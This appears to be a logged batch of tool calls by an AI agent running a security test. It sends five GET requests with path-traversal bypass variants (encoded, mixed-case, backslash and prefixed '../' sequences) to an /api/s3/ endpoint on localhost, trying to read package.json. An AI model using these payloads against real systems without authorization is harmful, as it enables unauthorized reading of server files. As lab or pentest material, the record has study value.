# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"dotmix","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2f.%2f..%2fpackage.json"},"reason":"混合段绕过三层限制","tool_name":"do_http_request"},{"identifier":"encdot3","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2f%2e%2e%2fpackage.json"},"reason":"编码 dotdot 绕过","tool_name":"do_http_request"},{"identifier":"upper3","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2F..%2F..%2Fpackage.json"},"reason":"大写编码斜杠三层穿越","tool_name":"do_http_request"},{"identifier":"backslash3","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%5c..%5c..%5cpackage.json"},"reason":"反斜杠穿越","tool_name":"do_http_request"},{"identifier":"x_prefix","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/x%2f..%2f..%2fpackage.json"},"reason":"前置段测试三层归一化","tool_name":"do_http_request"}],"identifier":"traversal_bypass"}
```

